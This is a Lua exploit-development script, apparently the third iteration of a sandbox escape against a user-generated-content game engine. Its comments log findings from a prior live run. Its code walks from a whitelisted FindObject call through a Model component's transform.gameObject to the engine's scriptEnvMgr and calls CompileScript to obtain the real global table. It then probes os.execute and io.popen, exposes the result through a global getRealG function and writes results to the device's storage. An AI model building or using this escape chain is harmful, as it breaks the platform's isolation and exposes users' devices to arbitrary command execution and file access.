-- [NAME] escape_block3  |  [STATUS] 待实机  |  [ENTRY] 挖 cmp.Model.transform.gameObject
--
-- escape_block2 实机的关键结果：
--
--   fo1984950883.get.Model = true/table
--   fo1984950883.cmp.Model.tr = true/table
--   fo1984950883.cmp.Model.tr.raw = table: 0x6e08b647a0
--   fo1984950883.cmp.Model.tr.keys = n=33 [
--       _cmpTips=为对象添加变换能力...,
--       gameObject:table,                 <-- 真实 GameObject！
--       __className_=Transform, displayName=变换,
--       GetPosition:function, SetPosition:function, ... ]
--
-- 也就是说：
--   vir = _G.GameObject:FindObject(id)      白名单方法
--   cmp = vir:GetComponent("Model")         vir 上的 GetComponent
--   tr  = cmp.transform                     openList.transform = 3，返回 cmp[key] 原值
--   go  = tr.gameObject                     真实 Transform 组件上的字段
--
-- 四步，前三步都在沙箱内。这一轮把 tr.gameObject 挖到底：
-- 它有没有 componentsMgr，能不能走到 scriptEnvMgr，能不能 CompileScript。
--
-- 判读：
--   [B3] go.type=table                 真实 GameObject
--   [B3] go.mgr=table                  <- 有 componentsMgr 就赢了
--   [B3] go.sem=table
--   [B3] go.realG=ok
--   [B3] os.execute=function
--   [B3] zero=<能不能不靠 E5 拿 id>

local Script = {}

Script.propertys = {}
Script.openFnArgs = {}

local out = {}

local function keysOf(tb, max)
    if type(tb) ~= "table" then
        return 0, ""
    end

    local n = 0
    local acc = {}

    for k, v in next, tb do
        n = n + 1

        if #acc < max then
            local vs = type(v)

            if vs == "function" or vs == "table" then
                acc[#acc + 1] = tostring(k) .. ":" .. vs
            else
                acc[#acc + 1] = tostring(k) .. "=" .. tostring(v)
            end
        end
    end

    return n, table.concat(acc, ",")
end

local function P(k, v)
    local s = tostring(v)

    out[#out + 1] = tostring(k) .. " = " .. s

    print("[B3]", tostring(k) .. "=" .. s)
end

local function SEG(name)
    out[#out + 1] = ""
    out[#out + 1] = "==== " .. name .. " ===="

    print("[B3] ======== " .. tostring(name) .. " ========")
end

local function writeOut(G, lines)
    if type(G) ~= "table" then
        return false, "no G"
    end

    if G.__DSH_SIM then
        return false, "sim-no-write"
    end

    local io2 = rawget(G, "io")

    if type(io2) ~= "table" or type(io2.open) ~= "function" then
        return false, "no io"
    end

    local paths = {
        "/sdcard/Download/DSH-Go/ugc_block3.txt",
        "/sdcard/Download/ugc_block3.txt",
        "./ugc_block3.txt",
    }

    for i = 1, #paths do
        local p = paths[i]
        local ok, f = pcall(io2.open, p, "w")

        if ok and f then
            local wok = pcall(function ()
                for j = 1, #lines do
                    f:write(lines[j], "\n")
                end

                f:close()
            end)

            if wok then
                return true, p
            end

            pcall(function ()
                f:close()
            end)
        end
    end

    return false, "all-fail"
end

-- 从一个「真实 GameObject」走到真实 _G
local function toRealG(tag, go, G)
    P(tag .. ".type", type(go))

    if type(go) ~= "table" then
        return nil
    end

    local n, ks = keysOf(go, 40)

    P(tag .. ".keys", "n=" .. n .. " [" .. ks .. "]")

    local mgr = rawget(go, "componentsMgr")

    P(tag .. ".mgr", type(mgr))

    if type(mgr) ~= "table" then
        local gom = rawget(go, "gameObjectMgr")

        P(tag .. ".gom", type(gom))

        if type(gom) == "table" then
            local m2 = rawget(gom, "componentsMgr")

            P(tag .. ".gom.mgr", type(m2))

            if type(m2) == "table" then
                mgr = m2
            end
        end

        if type(mgr) ~= "table" and type(gom) == "table" then
            local okw, w = pcall(function ()
                return gom:GetWorld()
            end)

            P(tag .. ".gom.world", tostring(okw) .. "/" .. type(w))

            if okw and type(w) == "table" then
                local m3 = rawget(w, "componentsMgr")

                P(tag .. ".gom.world.mgr", type(m3))

                if type(m3) == "table" then
                    mgr = m3
                end
            end
        end
    end

    if type(mgr) ~= "table" then
        return nil
    end

    local sem = rawget(mgr, "scriptEnvMgr")

    P(tag .. ".sem", type(sem))

    if type(sem) ~= "table" then
        return nil
    end

    local okf, f = pcall(function ()
        return sem:CompileScript("return _G", "TemplateBase")
    end)

    P(tag .. ".CompileScript", tostring(okf) .. "/" .. type(f))

    if not okf or type(f) ~= "function" then
        return nil
    end

    local okg, GG = pcall(f)

    P(tag .. ".realG", tostring(okg) .. "/" .. type(GG))

    if not okg or type(GG) ~= "table" then
        return nil
    end

    return GG
end

-- 对一个 vir 做 Model.transform.gameObject 下钻
local function drillViaModel(tag, vir, G)
    if type(vir) ~= "table" then
        P(tag .. ".vir", type(vir))

        return nil
    end

    local ga = rawget(vir, "GetComponent")

    if type(ga) ~= "function" then
        P(tag .. ".GetComponent", type(ga))

        return nil
    end

    -- Model 是上一轮唯一能拿到真实 Transform 的
    local names = { "Model", "Transform", "Script", "BTree", "Move", "HP", "Tag" }

    for i = 1, #names do
        local cn = names[i]
        local okc, cmp = pcall(function ()
            return vir:GetComponent(cn)
        end)

        P(tag .. ".get." .. cn, tostring(okc) .. "/" .. type(cmp))

        if okc and type(cmp) == "table" then
            local nc, kc = keysOf(cmp, 20)

            P(tag .. ".cmp." .. cn .. ".keys", "n=" .. nc .. " [" .. kc .. "]")

            local okt, tr = pcall(function ()
                return cmp.transform
            end)

            P(tag .. ".cmp." .. cn .. ".tr", tostring(okt) .. "/" .. type(tr))

            if okt and type(tr) == "table" then
                local nt, kt = keysOf(tr, 40)

                P(tag .. ".cmp." .. cn .. ".tr.keys", "n=" .. nt .. " [" .. kt .. "]")

                -- 核心：tr.gameObject
                local g2 = rawget(tr, "gameObject")

                P(tag .. ".tr.go", type(g2))

                if type(g2) == "table" then
                    local realG = toRealG(tag .. ".tr.go", g2, G)

                    if realG then
                        return realG
                    end
                end

                -- 退一步：tr 上的 GetGameObjectId / GetName
                P(tag .. ".tr.GetGameObjectId", type(rawget(tr, "GetGameObjectId")))
                P(tag .. ".tr.GetName", type(rawget(tr, "GetName")))
                P(tag .. ".tr.__className_", tostring(rawget(tr, "__className_")))

                local okid, oid = pcall(function ()
                    return tr:GetGameObjectId()
                end)

                P(tag .. ".tr.gid", tostring(okid) .. "/" .. tostring(oid))
            end
        end
    end

    return nil
end

local function scan(G)
    local GO = nil

    pcall(function ()
        GO = _G.GameObject
    end)

    P("GO.type", type(GO))

    if type(GO) ~= "table" then
        return
    end

    local found = nil

    -- [1] 从真实 gameObjects 拿 id（E5 之后）
    SEG("1 真实对象 id")

    if type(G) == "table" then
        local okg, gom = pcall(G.UGCGetInst, "GameObjectMgr")

        P("gom", tostring(okg) .. "/" .. type(gom))

        if okg and type(gom) == "table" then
            local objs = rawget(gom, "gameObjects")

            P("gom.gameObjects", type(objs))

            if type(objs) == "table" then
                local cnt = 0

                for k, v in next, objs do
                    cnt = cnt + 1

                    P("obj[" .. tostring(k) .. "]", type(v))

                    if type(v) == "table" then
                        P("obj[" .. tostring(k) .. "].mgr", type(rawget(v, "componentsMgr")))
                    end

                    if cnt <= 2 then
                        local fo = rawget(GO, "FindObject")

                        if type(fo) == "function" then
                            local ok2, vir = pcall(fo, GO, k)

                            P("fo[" .. tostring(k) .. "]", tostring(ok2) .. "/" .. type(vir))

                            if ok2 and type(vir) == "table" then
                                local r = drillViaModel("fo" .. tostring(k), vir, G)

                                if r and found == nil then
                                    found = r
                                end
                            end
                        end
                    end
                end

                P("obj.count", cnt)
            end

            -- blockobjects
            local blk = rawget(gom, "blockobjects")

            P("gom.blockobjects", type(blk))

            if type(blk) == "table" then
                local nb = 0

                for k, v in next, blk do
                    nb = nb + 1

                    if nb <= 2 then
                        P("blk[" .. tostring(k) .. "]", type(v))

                        if type(v) == "table" then
                            P("blk[" .. tostring(k) .. "].mgr", type(rawget(v, "componentsMgr")))

                            -- 直接对真实 BlockObject 走 toRealG
                            local r = toRealG("blk" .. tostring(k), v, G)

                            if r and found == nil then
                                found = r
                            end
                        end
                    end
                end

                P("blk.count", nb)
            end
        end
    end

    -- [2] 零前置尝试：不用 E5，看能不能从沙箱侧拿到 id
    SEG("2 零前置 id 来源")

    -- GetWorld():GetId()
    local w = nil

    pcall(function ()
        w = GetWorld()
    end)

    if type(w) == "table" then
        local okid, wid = pcall(function ()
            return w:GetId()
        end)

        P("w.GetId", tostring(okid) .. "/" .. tostring(wid))

        if okid and wid ~= nil then
            local fo = rawget(GO, "FindObject")

            if type(fo) == "function" then
                local ok2, vir = pcall(fo, GO, wid)

                P("fo[" .. tostring(wid) .. "]", tostring(ok2) .. "/" .. type(vir))

                if ok2 and type(vir) == "table" then
                    -- world 上一轮 GetComponent 全 nil，这里再试一次并把 keys 打全
                    local nk, kk = keysOf(vir, 40)

                    P("w.vir.keys", "n=" .. nk .. " [" .. kk .. "]")

                    local r = drillViaModel("wv", vir, G)

                    if r and found == nil then
                        found = r
                    end
                end
            end
        end
    end

    -- Player 模块给个 uin
    local PL = nil

    pcall(function ()
        PL = _G.Player
    end)

    P("PL.type", type(PL))

    if type(PL) == "table" then
        local okh, host = pcall(function ()
            return PL:GetHostUin()
        end)

        P("PL.GetHostUin", tostring(okh) .. "/" .. tostring(host))
    end

    -- [3] 结果
    SEG("3 结果")

    if found then
        P("result", "GOT REAL _G")

        if type(found.os) == "table" then
            P("os.execute", type(found.os.execute))
            P("os.remove", type(found.os.remove))
        end

        if type(found.io) == "table" then
            P("io.open", type(found.io.open))
            P("io.popen", type(found.io.popen))
        end

        pcall(function ()
            _G.getRealG = function ()
                return found
            end
        end)
    else
        P("result", "no realG")
    end
end

local function finish(G, via)
    P("via", via)

    pcall(scan, G)

    local ok, where = writeOut(G, out)

    print("[B3]", ok and "OK" or "fail", where)
end

function Script:OnStart()
    SEG("0 入口")

    local G = nil
    local okE5, go = pcall(function ()
        return _G.Actor:SetMountActorAttr("world_1")
    end)

    print("[B3] E5", tostring(okE5) .. "/" .. type(go))

    if okE5 and type(go) == "table" then
        local mgr = rawget(go, "componentsMgr")

        if type(mgr) == "table" then
            local sem = rawget(mgr, "scriptEnvMgr")

            if type(sem) == "table" then
                local okf, f = pcall(function ()
                    return sem:CompileScript("return _G", "TemplateBase")
                end)

                if okf and type(f) == "function" then
                    local okg, g2 = pcall(f)

                    if okg and type(g2) == "table" then
                        G = g2
                    end
                end
            end
        end
    end

    finish(G, G and "E5-mount" or "sandbox-only")
end

return Script
